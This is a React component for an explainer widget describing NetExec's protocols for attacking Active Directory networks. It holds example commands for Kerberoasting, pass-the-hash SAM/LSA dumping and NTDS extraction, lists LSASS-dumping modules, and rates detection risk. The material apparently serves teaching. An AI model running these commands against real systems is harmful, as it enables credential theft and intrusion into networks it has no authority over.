import { useState } from "react";
import { Choices, Command, Widget } from "./Widget";

interface ProtocolNode {
  id: string;
  name: string;
  category: "identity" | "exec" | "secrets";
  port: string;
  transport: string;
  summary: string;
  command: string;
  modules: string[];
  opsec: "Low Risk" | "Medium Risk" | "High Risk (Creates Service/Noise)";
}

const PROTOCOLS: ProtocolNode[] = [
  {
    id: "ldap",
    name: "LDAP / LDAPS",
    category: "identity",
    port: "389 / 636",
    transport: "TCP / Kerberos / TLS",
    summary:
      "Active Directory object enumeration, bloodhound collection, delegation checks, and ADCS audits.",
    command: "nxc ldap 10.10.10.10 -u 'jdoe' -p 'Pass123' --bloodhound -c All",
    modules: ["adcs", "maq", "pre2k", "whisker", "rbcd", "ldap-checker"],
    opsec: "Low Risk",
  },
  {
    id: "kerberos",
    name: "Kerberos & PKINIT",
    category: "identity",
    port: "88",
    transport: "TCP / UDP",
    summary:
      "Stealthy authentication avoiding NTLM challenge-response. AS-REP roasting and Kerberoasting.",
    command: "nxc ldap dc01.corp.local -u 'jdoe' -p 'Pass123' --kerberoasting hashes.txt",
    modules: ["--use-kcache", "--aesKey", "--pfx", "--cert-pem"],
    opsec: "Low Risk",
  },
  {
    id: "smb",
    name: "SMB / CIFS",
    category: "exec",
    port: "445 / 139",
    transport: "TCP / NetBIOS",
    summary:
      "Share enumeration, file spidering, relay target lists, local SAM/LSA dumping, and remote command execution.",
    command: "nxc smb 10.10.10.0/24 -u 'Admin' -H 'hash...' --sam --lsa",
    modules: ["spider_plus", "lsassy", "nanodump", "slinky", "coerce_plus"],
    opsec: "Medium Risk",
  },
  {
    id: "winrm",
    name: "WinRM",
    category: "exec",
    port: "5985 / 5986",
    transport: "HTTP / HTTPS SOAP",
    summary:
      "Administrative remote PowerShell execution without dropping temporary binaries or creating Windows services.",
    command: "nxc winrm 10.10.10.100 -u 'Admin' -p 'Pass123' -X 'Get-Process'",
    modules: ["-x (cmd)", "-X (PowerShell)"],
    opsec: "Low Risk",
  },
  {
    id: "wmi",
    name: "Native WMI",
    category: "exec",
    port: "135 / RPC",
    transport: "DCOM / RPC",
    summary:
      "Native WMI protocol execution spawning processes under WmiPrvSE.exe without touching SMB services.",
    command: "nxc wmi 10.10.10.100 -u 'Admin' -p 'Pass123' -x 'whoami'",
    modules: ["Process.Create", "WMI queries"],
    opsec: "Low Risk",
  },
  {
    id: "mssql",
    name: "MSSQL Server",
    category: "exec",
    port: "1433",
    transport: "TDS / TCP",
    summary:
      "SQL query execution, privilege escalation through DB links, and OS command execution via xp_cmdshell.",
    command: "nxc mssql 10.10.10.50 -u 'sa' -p 'Pass123' -x 'whoami'",
    modules: ["mssql_priv", "xp_cmdshell", "xp_dirtree"],
    opsec: "Medium Risk",
  },
  {
    id: "rdp",
    name: "RDP / Desktop",
    category: "exec",
    port: "3389",
    transport: "TCP / RDP",
    summary:
      "Network Level Authentication (NLA) verification, Restricted Admin validation, and unauthenticated screenshots.",
    command: "nxc rdp 10.10.10.100 --screenshot --res 1024x768",
    modules: ["--screenshot", "--nla"],
    opsec: "Low Risk",
  },
  {
    id: "secrets",
    name: "Secrets & Vault",
    category: "secrets",
    port: "Local / RPC",
    transport: "DRSUAPI / LSASS / DPAPI",
    summary:
      "Extraction of SAM, LSA, DPAPI, NTDS.dit via DCSync, Windows LAPS passwords, and LSASS memory parsing.",
    command: "nxc smb dc01.corp.local -u 'Admin' -p 'Pass123' --ntds",
    modules: ["nanodump", "handlekatz", "lsassy", "ntdsutil", "--laps"],
    opsec: "High Risk (Creates Service/Noise)",
  },
  {
    id: "db",
    name: "SQLite Engine",
    category: "secrets",
    port: "Internal",
    transport: "SQLite (~/.nxc)",
    summary:
      "Automated indexing of credentials, discovered hosts, pwned administrative status, and relay target exports.",
    command: "nxc db creds --pwn3d --export hashcat -o cracked.txt",
    modules: ["workspace", "creds", "hosts", "export"],
    opsec: "Low Risk",
  },
];

const GROUPS = [
  ["all", "All"],
  ["identity", "Directory and login"],
  ["exec", "Running commands"],
  ["secrets", "Passwords and database"],
] as const;

export function NetExecArchitecture() {
  const [group, setGroup] = useState<(typeof GROUPS)[number][0]>("all");
  const [chosenId, setChosenId] = useState("smb");
  const shown = PROTOCOLS.filter((p) => group === "all" || p.category === group);
  const chosen = shown.find((p) => p.id === chosenId) ?? shown[0];

  return (
    <Widget
      title="What NetExec can talk to"
      note="One tool, 100 threads by default. Everything it finds goes into a database in ~/.nxc. Choose a protocol."
    >
      <Choices label="Protocols" options={GROUPS} value={group} onChange={setGroup} />
      <div className="mt-5 grid gap-x-10 gap-y-6 md:grid-cols-[minmax(0,1fr)_minmax(0,1.35fr)]">
        <ul className="self-start border-t border-line">
          {shown.map((p) => (
            <li key={p.id} className="border-b border-line">
              <button
                type="button"
                aria-pressed={p.id === chosen.id}
                onClick={() => setChosenId(p.id)}
                className="flex w-full items-baseline justify-between gap-4 py-2.5 text-left hover:underline aria-pressed:bg-foreground aria-pressed:px-3 aria-pressed:text-background"
              >
                <span className="font-semibold">{p.name}</span>
                <span className="text-right text-[0.9375rem] tabular-nums">{p.port}</span>
              </button>
            </li>
          ))}
        </ul>
        <div>
          <p className="font-display text-xl">{chosen.name}</p>
          <p className="mt-2 leading-normal">{chosen.summary}</p>
          <dl className="mt-4 space-y-1.5 text-[0.9375rem] leading-normal">
            {[
              ["Port", chosen.port],
              ["Travels over", chosen.transport],
              ["Chance of being seen", chosen.opsec],
              ["Modules and flags", chosen.modules.join(", ")],
            ].map(([name, value]) => (
              <div key={name}>
                <dt className="inline text-soft">{name}: </dt>
                <dd className="inline font-semibold">{value}</dd>
              </div>
            ))}
          </dl>
        </div>
      </div>
      <Command code={chosen.command} />
    </Widget>
  );
}
